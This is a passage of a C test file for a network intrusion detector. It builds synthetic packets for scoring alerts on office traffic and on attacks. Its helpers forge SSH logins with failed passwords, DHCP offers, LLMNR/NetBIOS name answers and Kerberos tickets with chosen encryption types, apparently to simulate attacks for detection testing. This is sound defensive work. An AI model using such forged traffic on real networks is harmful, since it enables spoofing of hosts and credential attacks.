/*
 * Detection quality: what WARDEN says about ordinary office traffic and about attacks.
 *
 * Every scenario runs in a process of its own, packet by packet, on a clock of its own. An
 * ORDINARY scenario may raise nothing above LOW. An ATTACK must raise the named alert with at least
 * the given severity. Most ordinary ones are false alarms that WARDEN really raised once, and most
 * attacks are ones that it really missed. The budget is zero in both directions: whoever changes a
 * detector sees here at once what else changes.
 *
 * ./test_lab_quality <part of a name>   runs only those and prints every alert.
 */
#include "lab.h"
#include "lab_traffic.h"

#include "app_config.h"
#include "behavior.h"
#include "capture_lanes.h"
#include "siphon.h"
#include "warden.h"

#include <arpa/inet.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define GW     "192.168.50.1"
#define SENSOR "192.168.50.10"
#define NAS    "192.168.50.20"
#define PC     "192.168.50.41"
#define PC2    "192.168.50.42"
#define PC3    "192.168.50.43"
#define TV     "192.168.50.62"
#define DC     "192.168.50.80"
#define STRANGER "192.168.50.66"          /* in the network, on nobody's watchlist */
#define NET    "198.51.100.7"             /* on the internet */

static double T;
static int g_vlan;      /* tag of the frames, as on a trunk mirror */
static const char *GWM, *SENSM;

/* ------------------------------------------------------------------ frames */

static uint16_t sum16(const uint8_t *p, int n) {
    uint32_t s = 0;
    for (; n > 1; n -= 2, p += 2) s += (uint32_t)(p[0] << 8 | p[1]);
    if (n) s += (uint32_t)(p[0] << 8);
    while (s >> 16) s = (s & 0xffff) + (s >> 16);
    return (uint16_t)~s;
}

static void mac_of(const char *text, uint8_t *o) {
    unsigned b[6] = {0};
    sscanf(text, "%x:%x:%x:%x:%x:%x", b, b + 1, b + 2, b + 3, b + 4, b + 5);
    for (int i = 0; i < 6; i++) o[i] = (uint8_t)b[i];
}

static void mac_for(const char *ip, uint8_t *o) {
    static const uint8_t mdns[6] = {1, 0, 0x5e, 0, 0, 0xfb};
    for (int i = 0; i < H_COUNT; i++)
        if (!strcmp(lab_office[i].ip, ip)) { mac_of(lab_office[i].mac, o); return; }
    if (!strcmp(ip, "255.255.255.255")) memset(o, 0xff, 6);
    else if (!strncmp(ip, "224.", 4)) memcpy(o, mdns, 6);
    else if (!strncmp(ip, "192.168.50.", 11)) { uint8_t m[6] = {2, 0x1a, 0xb0, 0, 0, (uint8_t)atoi(ip + 11)}; memcpy(o, m, 6); }
    else mac_of(GWM, o);
}

/* With ASHWIRE_LAB_WORKERS the packets take the way of a busy network: several threads, the
 * decisions in order (capture_lanes.h). The clock then goes on second by second, when all is done. */
typedef struct { uint8_t f[2000]; int n; double t; PacketRecord p; IdsPrepared *q; } Slot;
static void *slot_new(void) { Slot *s = calloc(1, sizeof(*s)); if (s) s->q = ids_prepared_new(); return s; }
static void slot_free(void *v) { ids_prepared_free(((Slot *)v)->q); free(v); }
static void slot_work(void *v) {
    Slot *s = v;
    full_monitor_dissect_frame_sandbox(1, s->f, s->n, &s->p);
    s->p.timestamp = s->t;
    s->p.length = s->n;
    ids_prepare(s->q);
}
static void slot_judge(void *v) { Slot *s = v; ids_process_prepared(s->q, &s->p, 0); }
static CaptureLanes *g_lanes;

static void feed_lanes(const uint8_t *f, int n) {
    static const LaneOps ops = {slot_new, slot_free, slot_work, slot_judge};
    static long second;
    if (!g_lanes) g_lanes = lanes_open(atoi(getenv("ASHWIRE_LAB_WORKERS")), &ops);
    if ((long)T != second) { lanes_drain(g_lanes); ids_set_virtual_clock((double)(second = (long)T)); }
    Slot *s = lanes_next(g_lanes);
    memcpy(s->f, f, (size_t)n);
    s->n = n;
    s->t = T;
    ids_intake(s->q, 1, &s->p, s->f, n, 0);
    lanes_push(g_lanes);
}

static void feed(const uint8_t *f, int n) {
    static PacketRecord p;
    if (getenv("ASHWIRE_LAB_WORKERS")) { feed_lanes(f, n); return; }
    ids_set_virtual_clock(T);
    full_monitor_dissect_frame_sandbox(1, f, n, &p);
    p.timestamp = T;
    p.length = n;
    ids_process_packet_dlt(1, &p, f, n);
}

static void ip4(const char *s, const char *d, int proto, const uint8_t *l4, int n) {
    uint8_t f[2000] = {0}, *ip = f + 14;
    mac_for(d, f);
    mac_for(s, f + 6);
    f[12] = 8;
    int t = 20 + n;
    ip[0] = 0x45; ip[2] = (uint8_t)(t >> 8); ip[3] = (uint8_t)t; ip[8] = 64; ip[9] = (uint8_t)proto;
    inet_pton(AF_INET, s, ip + 12);
    inet_pton(AF_INET, d, ip + 16);
    uint16_t c = sum16(ip, 20);
    ip[10] = (uint8_t)(c >> 8); ip[11] = (uint8_t)c;
    memcpy(ip + 20, l4, (size_t)n);
    if (g_vlan) { memmove(f + 16, f + 12, (size_t)(22 + n)); f[12] = 0x81; f[13] = 0; f[14] = 0; f[15] = (uint8_t)g_vlan; }
    feed(f, 38 + n < 60 ? 60 : g_vlan ? 38 + n : 34 + n);
}

static void udp(const char *s, int sp, const char *d, int dp, const void *b, int n) {
    uint8_t l[1600] = {(uint8_t)(sp >> 8), (uint8_t)sp, (uint8_t)(dp >> 8), (uint8_t)dp, (uint8_t)((8 + n) >> 8), (uint8_t)(8 + n)};
    memcpy(l + 8, b, (size_t)n);
    ip4(s, d, 17, l, 8 + n);
}

enum { FIN = 1, SYN = 2, RST = 4, PSH = 8, ACK = 16 };
static void tcp(const char *s, int sp, const char *d, int dp, uint32_t seq, uint32_t ack, int fl, const void *b, int n) {
    uint8_t l[1600] = {(uint8_t)(sp >> 8), (uint8_t)sp, (uint8_t)(dp >> 8), (uint8_t)dp,
                       (uint8_t)(seq >> 24), (uint8_t)(seq >> 16), (uint8_t)(seq >> 8), (uint8_t)seq,
                       (uint8_t)(ack >> 24), (uint8_t)(ack >> 16), (uint8_t)(ack >> 8), (uint8_t)ack, 0x50, (uint8_t)fl, 0xff, 0xff};
    if (n) memcpy(l + 20, b, (size_t)n);
    ip4(s, d, 6, l, 20 + n);
}

static void arp(const char *eth, int op, const char *smac, const char *sip, const char *tmac, const char *tip) {
    uint8_t f[60] = {0}, *a = f + 14;
    if (op == 1) memset(f, 0xff, 6); else mac_of(tmac, f);
    mac_of(eth, f + 6);
    f[12] = 8; f[13] = 6;
    a[1] = 1; a[2] = 8; a[4] = 6; a[5] = 4; a[7] = (uint8_t)op;
    mac_of(smac, a + 8); inet_pton(AF_INET, sip, a + 14);
    mac_of(tmac, a + 18); inet_pton(AF_INET, tip, a + 24);
    feed(f, 60);
}

/* ------------------------------------------------------------- conversations */

typedef struct { const char *c, *s; int cp, sp; uint32_t cq, sq; } Conn;

static Conn open_conn(const char *c, int cp, const char *s, int sp) {
    Conn k = {c, s, cp, sp, 1001, 5001};
    tcp(c, cp, s, sp, 1000, 0, SYN, NULL, 0); T += 0.002;
    tcp(s, sp, c, cp, 5000, 1001, SYN | ACK, NULL, 0); T += 0.002;
    tcp(c, cp, s, sp, 1001, 5001, ACK, NULL, 0);
    return k;
}
static void up(Conn *k, const void *b, int n)   { tcp(k->c, k->cp, k->s, k->sp, k->cq, k->sq, PSH | ACK, b, n); k->cq += (uint32_t)n; T += 0.002; }
static void down(Conn *k, const void *b, int n) { tcp(k->s, k->sp, k->c, k->cp, k->sq, k->cq, PSH | ACK, b, n); k->sq += (uint32_t)n; T += 0.002; }
static void say(Conn *k, const char *t)    { up(k, t, (int)strlen(t)); }
static void answer(Conn *k, const char *t) { down(k, t, (int)strlen(t)); }
static void hang_up(Conn *k) {
    tcp(k->c, k->cp, k->s, k->sp, k->cq, k->sq, FIN | ACK, NULL, 0); T += 0.002;
    tcp(k->s, k->sp, k->c, k->cp, k->sq, k->cq + 1, FIN | ACK, NULL, 0); T += 0.002;
    tcp(k->c, k->cp, k->s, k->sp, k->cq + 1, k->sq + 1, ACK, NULL, 0);
}
static void noise(uint8_t *b, int n) { for (int i = 0; i < n; i++) b[i] = (uint8_t)(rand() | 1); }

/* The packet sizes of OpenSSH 10 with chacha20-poly1305, recorded from real sessions. `wrong`
 * passwords are refused before the end or the success. */
static int g_ssh_port = 22;
static void ssh(const char *c, int cp, const char *s, int wrong, int success) {
    uint8_t b[1700];
    noise(b, sizeof(b));
    Conn k = open_conn(c, cp, s, g_ssh_port);
    say(&k, "SSH-2.0-OpenSSH_10.6\r\n");
    answer(&k, "SSH-2.0-OpenSSH_10.6\r\n");
    static const int kex[] = {-992, 1552, 1232};
    for (int i = 0; i < 3; i++) { memset(b, 0, 8); b[5] = 20; if (kex[i] < 0) down(&k, b, -kex[i]); else up(&k, b, kex[i]); }
    uint8_t n[448];
    noise(n, sizeof(n));
    memset(n, 0, 16); n[3] = 12; n[4] = 10; n[5] = 21;      /* NEWKEYS, then the first sealed packet */
    down(&k, n, 380);
    up(&k, n, 84);
    noise(b, sizeof(b));
    up(&k, b, 44); down(&k, b, 44);                         /* "may I sign in" - "you may try" */
    up(&k, b, 60); down(&k, b, 352);
    for (int i = 0; i < wrong; i++) { up(&k, b, 148); T += 0.3; down(&k, b, 76); }
    if (success) {
        up(&k, b, 308); down(&k, b, 28);
        up(&k, b, 112); down(&k, b, 280); down(&k, b, 164); down(&k, b, 44); up(&k, b, 52); down(&k, b, 72); down(&k, b, 124);
    }
    hang_up(&k);
}

static void http(const char *c, int cp, const char *s, int sp, const char *request, const char *reply) {
    Conn k = open_conn(c, cp, s, sp);
    say(&k, request);
    if (reply) answer(&k, reply);
    hang_up(&k);
}

static int put_name(uint8_t *o, const char *n) {
    int w = 0;
    while (*n) {
        const char *d = strchr(n, '.');
        int l = d ? (int)(d - n) : (int)strlen(n);
        o[w++] = (uint8_t)l;
        memcpy(o + w, n, (size_t)l);
        w += l;
        n += l + (d != NULL);
    }
    o[w++] = 0;
    return w;
}

static void dns(const char *c, const char *name, const char *const *ips, int n, int ttl) {     /* n < 0: no such name */
    uint8_t b[900] = {0, 7, 1, 0, 0, 1};
    int w = 12 + put_name(b + 12, name);
    b[w + 1] = 1; b[w + 3] = 1; w += 4;
    udp(c, 40000, GW, 53, b, w);
    T += 0.01;
    b[2] = 0x81; b[3] = (uint8_t)(0x80 | (n < 0 ? 3 : 0)); b[7] = (uint8_t)(n > 0 ? n : 0);
    for (int i = 0; i < n; i++) {
        uint8_t a[16] = {0xc0, 12, 0, 1, 0, 1, 0, 0, (uint8_t)(ttl >> 8), (uint8_t)ttl, 0, 4};
        inet_pton(AF_INET, ips[i], a + 12);
        memcpy(b + w, a, 16);
        w += 16;
    }
    udp(GW, 53, c, 40000, b, w);
}
static void dns1(const char *c, const char *name) { const char *ip = "203.0.113.10"; dns(c, name, &ip, 1, 300); }

static void dhcp_to(const char *server, const char *offered, const char *router, const char *relay) {
    uint8_t b[300] = {2, 1, 6};
    if (relay) inet_pton(AF_INET, relay, b + 24);
    inet_pton(AF_INET, offered, b + 16);
    mac_of("A4:83:E7:10:00:99", b + 28);
    static const uint8_t opt[] = {0x63, 0x82, 0x53, 0x63, 53, 1, 2, 54, 4};
    memcpy(b + 236, opt, sizeof(opt));
    int o = 236 + (int)sizeof(opt);
    inet_pton(AF_INET, server, b + o); o += 4;
    b[o++] = 3; b[o++] = 4; inet_pton(AF_INET, router, b + o); o += 4;
    b[o++] = 255;
    udp(server, 67, relay ? relay : "255.255.255.255", relay ? 67 : 68, b, o);
}
static void dhcp(const char *server, const char *offered, const char *router) { dhcp_to(server, offered, router, NULL); }

/* LLMNR (5355), NetBIOS (137) or mDNS (5353) answer: `name` is at `ip`. */
static void name_answer(const char *who, const char *to, int port, const char *name, const char *ip) {
    uint8_t b[300] = {1, 2, 0x84, 0, 0, 0, 0, 1};
    int w = 12;
    if (port == 137) {
        b[w++] = 32;
        for (int i = 0; i < 16; i++) {
            char c = i < (int)strlen(name) ? name[i] : i == 15 ? 0x20 : ' ';
            b[w++] = (uint8_t)('A' + ((c >> 4) & 15));
            b[w++] = (uint8_t)('A' + (c & 15));
        }
        b[w++] = 0;
        static const uint8_t rr[] = {0, 32, 0, 1, 0, 0, 0, 165, 0, 6, 0, 0};
        memcpy(b + w, rr, sizeof(rr)); w += (int)sizeof(rr);
    } else {
        w += put_name(b + w, name);
        static const uint8_t rr[] = {0, 1, 0, 1, 0, 0, 0, 30, 0, 4};
        memcpy(b + w, rr, sizeof(rr)); w += (int)sizeof(rr);
    }
    inet_pton(AF_INET, ip, b + w); w += 4;
    udp(who, port, to, port == 5353 ? 5353 : 50100, b, w);
}

/* Kerberos, DER: the tickets that a domain controller gives out. app 11 = AS-REP, 13 = TGS-REP */
static int der(uint8_t *o, int tag, const uint8_t *v, int n) {
    int h = n < 128 ? 2 : n < 256 ? 3 : 4;
    memmove(o + h, v, (size_t)n);
    o[0] = (uint8_t)tag;
    if (h == 2) o[1] = (uint8_t)n;
    else if (h == 3) { o[1] = 0x81; o[2] = (uint8_t)n; }
    else { o[1] = 0x82; o[2] = (uint8_t)(n >> 8); o[3] = (uint8_t)n; }
    return h + n;
}
static int der_int(uint8_t *o, int ctx, int v) { uint8_t i[3] = {2, 1, (uint8_t)v}; return der(o, 0xA0 | ctx, i, 3); }
static int der_str(uint8_t *o, int ctx, const char *s) { uint8_t t[120]; return der(o, 0xA0 | ctx, t, der(t, 0x1B, (const uint8_t *)s, (int)strlen(s))); }
static int der_name(uint8_t *o, int ctx, const char *a, const char *b) {
    uint8_t s[200], q[220], r[240];
    int n = der(s, 0x1B, (const uint8_t *)a, (int)strlen(a));
    if (b) n += der(s + n, 0x1B, (const uint8_t *)b, (int)strlen(b));
    n = der(q, 0x30, s, n);
    int w = der_int(r, 0, 2);
    w += der(r + w, 0xA1, q, n);
    n = der(q, 0x30, r, w);
    return der(o, 0xA0 | ctx, q, n);
}
static int der_sealed(uint8_t *o, int ctx, int etype) {
    uint8_t d[200], b[220], q[240];
    memset(d, 0x5a, 120);
    int n = der(b, 0x04, d, 120), w = der_int(q, 0, etype);
    w += der(q + w, 0xA2, b, n);
    n = der(b, 0x30, q, w);
    return der(o, 0xA0 | ctx, b, n);
}
static void ticket(const char *client, const char *user, const char *service, const char *host, int etype, int as) {
    uint8_t t[700], q[760], b[900], m[1000];
    int w = der_int(t, 0, 5);
    w += der_str(t + w, 1, "LAB.EXAMPLE");
    w += der_name(t + w, 2, service, host);
    w += der_sealed(t + w, 3, as ? 18 : etype);
    int n = der(q, 0x30, t, w);
    n = der(t, 0x61, q, n);
    memcpy(q, t, (size_t)n);
    w = der_int(b, 0, 5);
    w += der_int(b + w, 1, as ? 11 : 13);
    w += der_str(b + w, 3, "LAB.EXAMPLE");
    w += der_name(b + w, 4, user, NULL);
    w += der(b + w, 0xA5, q, n);
    w += der_sealed(b + w, 6, as ? etype : 18);
    n = der(m, 0x30, b, w);
    n = der(b, as ? 0x6B : 0x6D, m, n);
    udp(DC, 88, client, 45000, b, n);
}

/* ------------------------------------------------------------ ordinary office */

static void o_comtr(void) {
    static const char *const s[] = {"www.trendyol.com.tr", "www.hurriyet.com.tr", "www.garantibbva.com.tr", "www.mynet.com.tr", "www.n11.com.tr", "www.arcelik.com.tr", "www.turkiye.gov.tr", "www.bbc.co.uk", "www.itv.co.uk"};
    for (int i = 0; i < 9; i++) { char ip[20]; snprintf(ip, sizeof(ip), "203.0.113.%d", 10 + i); const char *p = ip; dns(PC, s[i], &p, 1, 120); T += 60; }
}
static void o_loadbalancer(void) {
    static const char *const ip[] = {"203.0.113.1", "203.0.113.2", "203.0.113.3", "203.0.113.4", "203.0.113.5", "203.0.113.6", "203.0.113.7", "203.0.113.8"};
    for (int i = 0; i < 10; i++) { dns(PC, "app.example-saas.com", ip, 8, 60); T += 50; }
}
static void o_wpad(void) { for (int i = 0; i < 60; i++) { dns(PC, "wpad.lan", NULL, -1, 0); dns(PC, "wpad.corp.example.com", NULL, -1, 0); T += 5; } }
static void o_ads(void) {
    static const char *const d[] = {"googletagmanager.com", "googletagservices.com", "googleadservices.com", "scorecardresearch.com", "rubiconproject.com", "3lift.com", "33across.com", "360yield.com", "4dex.io", "1rx.io", "media6degrees.com", "stickyadstv.com", "w55c.net", "2mdn.net", "cloudflareinsights.com", "googleoptimize.com", "w3schools.com", "1password.com", "washingtonpost.com", "businessinsider.com", "psychologytoday.com", "9gag.com", "4chan.org", "247sports.com", "500px.com", "8tracks.com", "time4learning.com", "web2py.com", "mp3tag.de", "change4life.com", "adnxs.com", "casalemedia.com", "criteo.com", "taboola.com", "outbrain.com", "pubmatic.com"};
    for (int r = 0; r < 3; r++) for (unsigned i = 0; i < sizeof(d) / sizeof(*d); i++) { dns1(PC, d[i]); T += 0.8; }
}
/* A mail server asks block lists about every sender: hardly any of these names exists. */
static void o_mail(void) { for (int i = 0; i < 120; i++) { char n[64]; snprintf(n, sizeof(n), "%d.%d.0.%d.zen.spamhaus.org", i % 250, i % 7, 100 + i % 90); dns(NAS, n, NULL, -1, 0); T += 1; } }
static void o_http2(void) {      /* a wiki over HTTP/2: words of SQL, pages with gzip */
    static const uint8_t ask[] = {0x50, 0x52, 0x49, 0x20, 0x2a, 0x20, 0x48, 0x54, 0x54, 0x50, 0x2f, 0x32, 0x2e, 0x30, 0x0d, 0x0a, 0x0d, 0x0a, 0x53, 0x4d, 0x0d, 0x0a, 0x0d, 0x0a, 0x00, 0x00, 0x00, 0x04, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x37, 0x01, 0x05, 0x00, 0x00, 0x00, 0x01, 0x82, 0x44, 0xa8, 0x63, 0xc1, 0xba, 0x99, 0x8d, 0xdb, 0x33, 0xff, 0x9d, 0xa0, 0xb6, 0xa3, 0x1e, 0xaf, 0xf7, 0x49, 0x69, 0x8c, 0xb6, 0x22, 0x73, 0x57, 0xfe, 0xd0, 0x5a, 0x0a, 0x44, 0xff, 0xb2, 0x1e, 0x9a, 0x4c, 0x94, 0x94, 0xbf, 0x15, 0x8e, 0x62, 0xc0, 0x0f, 0x86, 0x41, 0x89, 0x44, 0xe7, 0xad, 0x72, 0xf9, 0x1d, 0x35, 0xd0, 0x5f, 0x00, 0x00, 0x2d, 0x01, 0x05, 0x00, 0x00, 0x00, 0x03, 0x82, 0x44, 0xa8, 0x63, 0xc1, 0xba, 0x99, 0x8d, 0xdb, 0x33, 0xff, 0x9d, 0xa0, 0xb6, 0xa3, 0x1e, 0xaf, 0xf7, 0x49, 0x69, 0x8c, 0xb6, 0x22, 0x73, 0x57, 0xfe, 0xd0, 0x5a, 0x0a, 0x44, 0xff, 0xb2, 0x1e, 0x9a, 0x4c, 0x94, 0x94, 0xbf, 0x15, 0x8e, 0x62, 0xc0, 0x1f, 0x86, 0xbf, 0x00, 0x00, 0x2d, 0x01, 0x05, 0x00, 0x00, 0x00, 0x05, 0x82, 0x44, 0xa8, 0x63, 0xc1, 0xba, 0x99, 0x8d, 0xdb, 0x33, 0xff, 0x9d, 0xa0, 0xb6, 0xa3, 0x1e, 0xaf, 0xf7, 0x49, 0x69, 0x8c, 0xb6, 0x22, 0x73, 0x57, 0xfe, 0xd0, 0x5a, 0x0a, 0x44, 0xff, 0xb2, 0x1e, 0x9a, 0x4c, 0x94, 0x94, 0xbf, 0x15, 0x8e, 0x62, 0xc0, 0x2f, 0x86, 0xc0, 0x00, 0x00, 0x2d, 0x01, 0x05, 0x00, 0x00, 0x00, 0x07, 0x82, 0x44, 0xa8, 0x63, 0xc1, 0xba, 0x99, 0x8d, 0xdb, 0x33, 0xff, 0x9d, 0xa0, 0xb6, 0xa3, 0x1e, 0xaf, 0xf7, 0x49, 0x69, 0x8c, 0xb6, 0x22, 0x73, 0x57, 0xfe, 0xd0, 0x5a, 0x0a, 0x44, 0xff, 0xb2, 0x1e, 0x9a, 0x4c, 0x94, 0x94, 0xbf, 0x15, 0x8e, 0x62, 0xc0, 0xcf, 0x86, 0xc1, 0x00, 0x00, 0x2d, 0x01, 0x05, 0x00, 0x00, 0x00, 0x09, 0x82, 0x44, 0xa8, 0x63, 0xc1, 0xba, 0x99, 0x8d, 0xdb, 0x33, 0xff, 0x9d, 0xa0, 0xb6, 0xa3, 0x1e, 0xaf, 0xf7, 0x49, 0x69, 0x8c, 0xb6, 0x22, 0x73, 0x57, 0xfe, 0xd0, 0x5a, 0x0a, 0x44, 0xff, 0xb2, 0x1e, 0x9a, 0x4c, 0x94, 0x94, 0xbf, 0x15, 0x8e, 0x62, 0xc0, 0xd7, 0x86, 0xc2, 0x00, 0x00, 0x2d, 0x01, 0x05, 0x00, 0x00, 0x00, 0x0b, 0x82, 0x44, 0xa8, 0x63, 0xc1, 0xba, 0x99, 0x8d, 0xdb, 0x33, 0xff, 0x9d, 0xa0, 0xb6, 0xa3, 0x1e, 0xaf, 0xf7, 0x49, 0x69, 0x8c, 0xb6, 0x22, 0x73, 0x57, 0xfe, 0xd0, 0x5a, 0x0a, 0x44, 0xff, 0xb2, 0x1e, 0x9a, 0x4c, 0x94, 0x94, 0xbf, 0x15, 0x8e, 0x62, 0xc0, 0xdf, 0x86, 0xc3}, reply[] = {0x00, 0x00, 0x00, 0x04, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x06, 0x01, 0x04, 0x00, 0x00, 0x00, 0x01, 0x88, 0x5a, 0x83, 0x9b, 0xd9, 0xab, 0x00, 0x00, 0x7d, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01, 0x1f, 0x8b, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x02, 0xff, 0xed, 0xcc, 0xbd, 0x0d, 0x83, 0x30, 0x00, 0x44, 0xe1, 0x55, 0x4e, 0x0c, 0x80, 0x7b, 0x02, 0x6e, 0x10, 0x54, 0x09, 0x48, 0xc0, 0x02, 0x96, 0x71, 0x01, 0xca, 0x8f, 0xe5, 0x33, 0x62, 0xfd, 0x14, 0xac, 0x40, 0x79, 0xed, 0x93, 0xde, 0x37, 0xfc, 0x72, 0x60, 0x05, 0x13, 0xb2, 0x37, 0xd1, 0x91, 0xe7, 0x8a, 0xf7, 0xc6, 0x4c, 0x1c, 0x0c, 0x89, 0x25, 0x6a, 0xfa, 0xb4, 0xc5, 0x0c, 0x26, 0xdf, 0x14, 0xc6, 0xc5, 0x58, 0xee, 0x2c, 0x6c, 0x6d, 0xae, 0x6c, 0x31, 0x77, 0xcf, 0xae, 0x5d, 0xf0, 0x75, 0x9f, 0x80, 0x7e, 0x1a, 0x5f, 0xd7, 0xf7, 0xc0, 0x20, 0x57, 0xae, 0x5c, 0xb9, 0x72, 0xe5, 0xca, 0x95, 0x2b, 0x57, 0xae, 0x5c, 0xb9, 0x72, 0x6f, 0x75, 0xff, 0x19, 0xb3, 0xa4, 0x00, 0xc0, 0x0d, 0x00, 0x00, 0x00, 0x00, 0x02, 0x01, 0x04, 0x00, 0x00, 0x00, 0x03, 0x88, 0xbe, 0x00, 0x00, 0x7d, 0x00, 0x01, 0x00, 0x00, 0x00, 0x03, 0x1f, 0x8b, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x02, 0xff, 0xed, 0xcc, 0xbd, 0x0d, 0x83, 0x30, 0x00, 0x44, 0xe1, 0x55, 0x4e, 0x0c, 0x80, 0x7b, 0x02, 0x6e, 0x10, 0x54, 0x09, 0x48, 0xc0, 0x02, 0x96, 0x71, 0x01, 0xca, 0x8f, 0xe5, 0x33, 0x62, 0xfd, 0x14, 0xac, 0x40, 0x79, 0xed, 0x93, 0xde, 0x37, 0xfc, 0x72, 0x60, 0x05, 0x13, 0xb2, 0x37, 0xd1, 0x91, 0xe7, 0x8a, 0xf7, 0xc6, 0x4c, 0x1c, 0x0c, 0x89, 0x25, 0x6a, 0xfa, 0xb4, 0xc5, 0x0c, 0x26, 0xdf, 0x14, 0xc6, 0xc5, 0x58, 0xee, 0x2c, 0x6c, 0x6d, 0xae, 0x6c, 0x31, 0x77, 0xcf, 0xae, 0x5d, 0xf0, 0x75, 0x9f, 0x80, 0x7e, 0x1a, 0x5f, 0xd7, 0xf7, 0xc0, 0x20, 0x57, 0xae, 0x5c, 0xb9, 0x72, 0xe5, 0xca, 0x95, 0x2b, 0x57, 0xae, 0x5c, 0xb9, 0x72, 0x6f, 0x75, 0xff, 0x19, 0xb3, 0xa4, 0x00, 0xc0, 0x0d, 0x00, 0x00, 0x00, 0x00, 0x02, 0x01, 0x04, 0x00, 0x00, 0x00, 0x05, 0x88, 0xbe, 0x00, 0x00, 0x7d, 0x00, 0x01, 0x00, 0x00, 0x00, 0x05, 0x1f, 0x8b, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x02, 0xff, 0xed, 0xcc, 0xbd, 0x0d, 0x83, 0x30, 0x00, 0x44, 0xe1, 0x55, 0x4e, 0x0c, 0x80, 0x7b, 0x02, 0x6e, 0x10, 0x54, 0x09, 0x48, 0xc0, 0x02, 0x96, 0x71, 0x01, 0xca, 0x8f, 0xe5, 0x33, 0x62, 0xfd, 0x14, 0xac, 0x40, 0x79, 0xed, 0x93, 0xde, 0x37, 0xfc, 0x72, 0x60, 0x05, 0x13, 0xb2, 0x37, 0xd1, 0x91, 0xe7, 0x8a, 0xf7, 0xc6, 0x4c, 0x1c, 0x0c, 0x89, 0x25, 0x6a, 0xfa, 0xb4, 0xc5, 0x0c, 0x26, 0xdf, 0x14, 0xc6, 0xc5, 0x58, 0xee, 0x2c, 0x6c, 0x6d, 0xae, 0x6c, 0x31, 0x77, 0xcf, 0xae, 0x5d, 0xf0, 0x75, 0x9f, 0x80, 0x7e, 0x1a, 0x5f, 0xd7, 0xf7, 0xc0, 0x20, 0x57, 0xae, 0x5c, 0xb9, 0x72, 0xe5, 0xca, 0x95, 0x2b, 0x57, 0xae, 0x5c, 0xb9, 0x72, 0x6f, 0x75, 0xff, 0x19, 0xb3, 0xa4, 0x00, 0xc0, 0x0d, 0x00, 0x00, 0x00, 0x00, 0x02, 0x01, 0x04, 0x00, 0x00, 0x00, 0x07, 0x88, 0xbe, 0x00, 0x00, 0x7d, 0x00, 0x01, 0x00, 0x00, 0x00, 0x07, 0x1f, 0x8b, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x02, 0xff, 0xed, 0xcc, 0xbd, 0x0d, 0x83, 0x30, 0x00, 0x44, 0xe1, 0x55, 0x4e, 0x0c, 0x80, 0x7b, 0x02, 0x6e, 0x10, 0x54, 0x09, 0x48, 0xc0, 0x02, 0x96, 0x71, 0x01, 0xca, 0x8f, 0xe5, 0x33, 0x62, 0xfd, 0x14, 0xac, 0x40, 0x79, 0xed, 0x93, 0xde, 0x37, 0xfc, 0x72, 0x60, 0x05, 0x13, 0xb2, 0x37, 0xd1, 0x91, 0xe7, 0x8a, 0xf7, 0xc6, 0x4c, 0x1c, 0x0c, 0x89, 0x25, 0x6a, 0xfa, 0xb4, 0xc5, 0x0c, 0x26, 0xdf, 0x14, 0xc6, 0xc5, 0x58, 0xee, 0x2c, 0x6c, 0x6d, 0xae, 0x6c, 0x31, 0x77, 0xcf, 0xae, 0x5d, 0xf0, 0x75, 0x9f, 0x80, 0x7e, 0x1a, 0x5f, 0xd7, 0xf7, 0xc0, 0x20, 0x57, 0xae, 0x5c, 0xb9, 0x72, 0xe5, 0xca, 0x95, 0x2b, 0x57, 0xae, 0x5c, 0xb9, 0x72, 0x6f, 0x75, 0xff, 0x19, 0xb3, 0xa4, 0x00, 0xc0, 0x0d, 0x00, 0x00, 0x00, 0x00, 0x02, 0x01, 0x04, 0x00, 0x00, 0x00, 0x09, 0x88, 0xbe, 0x00, 0x00, 0x7d, 0x00, 0x01, 0x00, 0x00, 0x00, 0x09, 0x1f, 0x8b, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x02, 0xff, 0xed, 0xcc, 0xbd, 0x0d, 0x83, 0x30, 0x00, 0x44, 0xe1, 0x55, 0x4e, 0x0c, 0x80, 0x7b, 0x02, 0x6e, 0x10, 0x54, 0x09, 0x48, 0xc0, 0x02, 0x96, 0x71, 0x01, 0xca, 0x8f, 0xe5, 0x33, 0x62, 0xfd, 0x14, 0xac, 0x40, 0x79, 0xed, 0x93, 0xde, 0x37, 0xfc, 0x72, 0x60, 0x05, 0x13, 0xb2, 0x37, 0xd1, 0x91, 0xe7, 0x8a, 0xf7, 0xc6, 0x4c, 0x1c, 0x0c, 0x89, 0x25, 0x6a, 0xfa, 0xb4, 0xc5, 0x0c, 0x26, 0xdf, 0x14, 0xc6, 0xc5, 0x58, 0xee, 0x2c, 0x6c, 0x6d, 0xae, 0x6c, 0x31, 0x77, 0xcf, 0xae, 0x5d, 0xf0, 0x75, 0x9f, 0x80, 0x7e, 0x1a, 0x5f, 0xd7, 0xf7, 0xc0, 0x20, 0x57, 0xae, 0x5c, 0xb9, 0x72, 0xe5, 0xca, 0x95, 0x2b, 0x57, 0xae, 0x5c, 0xb9, 0x72, 0x6f, 0x75, 0xff, 0x19, 0xb3, 0xa4, 0x00, 0xc0, 0x0d, 0x00, 0x00, 0x00, 0x00, 0x02, 0x01, 0x04, 0x00, 0x00, 0x00, 0x0b, 0x88, 0xbe, 0x00, 0x00, 0x7d, 0x00, 0x01, 0x00, 0x00, 0x00, 0x0b, 0x1f, 0x8b, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x02, 0xff, 0xed, 0xcc, 0xbd, 0x0d, 0x83, 0x30, 0x00, 0x44, 0xe1, 0x55, 0x4e, 0x0c, 0x80, 0x7b, 0x02, 0x6e, 0x10, 0x54, 0x09, 0x48, 0xc0, 0x02, 0x96, 0x71, 0x01, 0xca, 0x8f, 0xe5, 0x33, 0x62, 0xfd, 0x14, 0xac, 0x40, 0x79, 0xed, 0x93, 0xde, 0x37, 0xfc, 0x72, 0x60, 0x05, 0x13, 0xb2, 0x37, 0xd1, 0x91, 0xe7, 0x8a, 0xf7, 0xc6, 0x4c, 0x1c, 0x0c, 0x89, 0x25, 0x6a, 0xfa, 0xb4, 0xc5, 0x0c, 0x26, 0xdf, 